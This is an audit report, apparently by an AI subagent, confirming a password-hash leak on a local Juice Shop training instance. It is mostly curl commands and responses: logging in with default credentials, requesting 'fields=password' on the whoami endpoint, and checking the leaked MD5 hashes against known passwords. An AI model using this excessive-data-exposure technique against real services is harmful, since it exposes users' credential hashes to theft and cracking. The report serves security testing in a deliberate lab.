# H11 Audit — passwordHashLeakChallenge

**Auditor**: independent subagent  
**Hypothesis**: Password hash of the logged-in user is obtainable from a REST API endpoint (excessive data exposure / fields param).  
**Class**: passwordHashLeakChallenge  
**Endpoint under test**: `GET /rest/user/whoami`  
**Audit status**: audited-confirmed

## Independent method

Designed a reproduction from the hypothesis alone (fields-parameter excess exposure on the user whoami API). Did not read verifier evidence `H11.md`.

1. Authenticated as a known default account via `POST /rest/user/login`.
2. Compared baseline `GET /rest/user/whoami` (no `fields`) vs requests that ask for `password` via the `fields` query parameter.
3. Confirmed the returned value is the account’s password hash (MD5 of the plaintext password).

## Reproduction (live, localhost:3000)

### 1. Login (admin)

```bash
TOKEN=$(curl -s -X POST http://localhost:3000/rest/user/login \
  -H 'Content-Type: application/json' \
  -d '{"email":"admin@juice-sh.op","password":"admin123"}' \
  | python3 -c "import sys,json; print(json.load(sys.stdin)['authentication']['token'])")
```

### 2. Baseline — no password in response

```bash
curl -s "http://localhost:3000/rest/user/whoami" -b "token=$TOKEN"
```

**Response:**
```json
{"user":{"id":1,"email":"admin@juice-sh.op","lastLoginIp":"","profileImage":"assets/public/images/uploads/defaultAdmin.png"}}
```

### 3. Exploit — request password via `fields`

Own payload (not copied from verifier):

```bash
curl -s "http://localhost:3000/rest/user/whoami?fields=password" -b "token=$TOKEN"
```

**Response:**
```json
{"user":{"password":"0192023a7bbd73250516f069df18b500"}}
```

Also with a multi-field request:

```bash
curl -s "http://localhost:3000/rest/user/whoami?fields=id,email,password" -b "token=$TOKEN"
```

**Response:**
```json
{"user":{"id":1,"email":"admin@juice-sh.op","password":"0192023a7bbd73250516f069df18b500"}}
```

### 4. Second account (jim) for independence

```bash
# login jim@juice-sh.op / ncc-1701, then:
curl -s "http://localhost:3000/rest/user/whoami?fields=password" -b "token=$JIM_TOKEN"
```

**Response:**
```json
{"user":{"password":"e541ca7ecf72b8d1286474fc613e5e45"}}
```

### 5. Hash verification

```text
MD5("admin123")  = 0192023a7bbd73250516f069df18b500  (matches leaked value)
MD5("ncc-1701")  = e541ca7ecf72b8d1286474fc613e5e45  (matches leaked value)
```

## Success criterion

- Default whoami omits `password`.
- Adding `fields=...password...` returns the stored password hash for the authenticated user.
- Returned value equals MD5 of that user’s plaintext password.

**Met.** Excessive data exposure via unrestricted field selection on `GET /rest/user/whoami`.

## Verdict

**audited-confirmed** — independently reproduced password hash leak via `GET /rest/user/whoami?fields=password` (cookie auth) on the live gym.
